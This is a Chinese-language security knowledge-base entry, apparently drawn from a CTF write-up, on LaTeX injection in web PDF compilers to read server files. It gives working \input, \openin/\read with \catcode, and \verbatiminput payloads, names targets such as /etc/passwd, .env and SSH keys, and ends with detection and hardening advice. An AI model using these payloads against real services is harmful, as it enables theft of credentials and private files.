---
id: web-generic-latex-input-read-arbitrary-file-read
title: 'LaTeX 注入任意文件读取：\input/\openin+\read 读系统文件，catcode 绕过 #/_/$/& 特殊字符与 verbatiminput 变体'
type: scenario
domain: web
path: web/generic/latex
technique: latex-input-openin-read-catcode-file-read
aliases:
- LaTeX 任意文件读取
- pdflatex input 读文件
- openin read 读文件
- catcode 绕过特殊字符
- verbatiminput 读文件
tags:
- latex
- pdflatex
- file-read
- injection
- catcode
- verbatiminput
- document-compiler
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V799
  verified_at: '2026-11-15T05:01:27+08:00'
  notes: '已对照原文与36图核对：图5 \input{/flag1} 直接读出 flag；图6 \openin+\read+\catcode #/_=11 读出含 #/_ 的 flag2；图7 $\catcode 批量置 12 + \input{/flag2} 成功；图8 verbatim 图标示意。修正：frontmatter 标题未加引号，'' #/_/$/&'' 被 YAML 当注释截断，已改为单引号包裹完整标题并同步 README 索引。路径/README 符合目录规范。未验证点：PoC 未本机执行；原文无受影响版本区间，未设 affected_versions。'
---

## 一句话结论

网站把用户输入的 LaTeX 代码拼进模板后交给 `pdflatex` 编译时，`\input{/目标文件}` 会把服务器上的文本作为 TeX 源码读入并渲染到 PDF，从而直接读取 `/etc/passwd`、flag 等文件；当文件包含 `#`、`_`、`$`、`&` 等 TeX 特殊字符时，`\input` 会报错，可用 `\catcode` 把特殊字符改成普通字符、用 `\openin`+\`\read` 逐行读取，或用 `\verbatiminput` 原样读入来绕过。

## 原理

- **编译型注入**：Web 服务通常把用户输入插入到固定的 `.tex` 头部/尾部之间（`\documentclass...\begin{document}<用户输入>\end{document}`），再执行 `pdflatex` 生成 PDF。TeX 会把输入当成文档代码解析，因此用户可以调用 TeX 的文件读取原语。
- **`\input{path}`**：TeX 基础原语，把指定文件当作 TeX 源码读取并展开。文件内容是纯文本时会被直接排版进 PDF（读取 `/flag1` 的截图显示 flag 以斜体出现在 PDF 中）；若是 `.tex` 文件也可用 `\include{}`。
- **为什么特殊字符会失败**：`#` 默认是宏参数（catcode 6）、`_` 是下标（catcode 8）、`$` 是数学模式、`&` 是对齐制表符；`\input` 把这些字节当语法解析，遇到 flag2 中的 `_` 与 `#` 会报错或吞字符，导致内容无法完整输出。
- **`\catcode` 改写**：TeX 的 catcode 决定字符类别，11 = 字母、12 = 其他。先用 `\catcode`\#=11`、`\catcode`\_=11` 把 `#`/`_` 变成字母再 `\read` 读取，内容即可原样输出；`$$ ... \catcode`\$=12 \catcode`\#=12 \catcode`\_=12 \catcode`\&=12 \input{/flag2} $$` 则是在数学模式中用 catcode 12 把四种特殊字符都变成普通字符后再 `\input`。
- **`\openin` + `\read`**：`\newread\file` 分配文件句柄，`\openin\file=path` 打开文件，`\read\file to\line` 读取一行到控制序列 `\line`，`\line` 输出，`\closein\file` 关闭；读取前先设置 `\catcode` 即可处理特殊字符。循环版用 `\loop\unless\ifeof\file ... \repeat` 读多行（本例 flag 单行，读一行即可）。
- **`\verbatiminput{path}`**：verbatim 宏包按原样读取文件内容，不解析其中的 TeX 特殊字符；需要在文档中先内联 `verbatim.sty` 的内容（`\makeatletter ... \makeatother`，粘贴时去掉行末 `%`），再调用 `\verbatiminput{/flag2}`，可绕过 catcode 处理。
- **前提**：文件读取不需要开启 shell escape；只要 pdflatex 进程对目标文件有读权限即可。若 TeX 配置了 `openin_any=p`（paranoid），绝对路径和 `..` 会被拒绝，需要文件位于 TEXMF 树内或配置为宽松。

## 触发条件

- 网站提供「输入 LaTeX → 输出 PDF/图片」功能，且用户输入未经过滤就进入 TeX 文档。
- 编译进程以可读敏感文件的权限运行（容器内常见 root；flag/配置文件在根目录或应用目录）。
- 目标文件是文本（TeX 源码或纯文本）；二进制文件读取可能乱码但同样可泄露。
- TeX 的 `openin_any` 未设置为 paranoid，允许绝对路径或目录穿越。

## 利用步骤

1. 确认输入会进入 TeX 编译：提交普通 LaTeX（如 `$1+1$`）观察是否返回 PDF/图片。
2. 直接读文件：提交 `\input{/etc/passwd}` 或 `\input{/flag1}`，查看 PDF 中是否出现文件内容。
3. 若目标文件含 `#`/`_` 等字符导致失败，改用 catcode 版本：
   ```
   \newread\file
   \openin\file=/flag2
   \catcode`\#=11
   \catcode`\_=11
   \read\file to\line
   \line
   \closein\file
   ```
4. 或改用在数学模式中批量设置 catcode 的版本：
   ```
   $$ \catcode `\$=12 \catcode `\#=12 \catcode `\_=12 \catcode `\&=12 \input{/flag2} $$
   ```
5. 或使用 `\verbatiminput`：内联 verbatim.sty 内容后提交 `\verbatiminput{/flag2}`。
6. 读取 `/etc/passwd`、应用配置、`.env`、源码、SSH 私钥等；若内容在 PDF 中被截断，可分多次读取或结合 `\openin` 按行读取。

## PoC

```latex
\input{/flag1}
```

```latex
\newread\file
\openin\file=/flag2
\catcode`\#=11
\catcode`\_=11
\read\file to\line
\line
\closein\file
```

```latex
$$ \catcode `\$=12 \catcode `\#=12 \catcode `\_=12 \catcode `\&=12 \input{/flag2} $$
```

```latex
\makeatletter
% 此处内联 verbatim.sty 内容（去掉行末的 %，避免注释掉后续行）
\makeatother
\verbatiminput{/flag2}
```

原文截图中，`\input{/flag1}` 直接读出 `flag{...}`；catcode 版本与 `$$...\input` 版本分别读出含 `#` 和 `_` 的 flag2；未在本机执行。

## 变体与关联

- 变体：`\include{path}` 可包含 `.tex` 文件；`\lstinputlisting{path}`（listings 宏包）也能按代码样式读文件。
- 变体：catcode 也可用于绕过输入层的 TeX 关键字黑名单（把 `\`、`{`、`}` 改成其他类别后再拼接执行）。
- 关联：[[web-generic-latex-write18-shell-escape-mpost-rce]]（同一 LaTeX 编译入口升级为命令执行）、[[web-generic-ssti-no-echo-append-source-route-readback]]（无回显模板注入用写文件/路由回读的思路）。
- 边界：`openin_any=p`、容器只挂载必要文件、以低权限用户运行编译器、或输入被严格白名单限制（只允许数学公式）时失效；`\input` 对二进制文件可能中断编译。

## 检测与防御

- 检测：提交内容中出现 `\input`、`\include`、`\openin`、`\read`、`\catcode`、`\verbatiminput`、`verbatim.sty` 等关键字；PDF 中出现 `/etc/passwd`、flag、配置内容等异常文本；编译进程读取应用目录外文件。
- 防御：不要在未沙箱的环境中直接编译用户 LaTeX；使用受限编译器（只允许公式子集）或在容器中编译并只挂载临时目录、以无敏感文件的最小权限用户运行。
- 配置：TeX Live 设置 `openin_any=p`（拒绝绝对路径与 `..`），把可读范围限制在 TEXMF 树；配合 chroot/容器隔离文件系统。
- 加固：输入层白名单只允许数学环境与有限宏；禁止 `\input`/`\openin`/`\read`/`\catcode` 等文件与类别操作（黑名单易被绕过，隔离更可靠）；编译后及时清理临时文件。
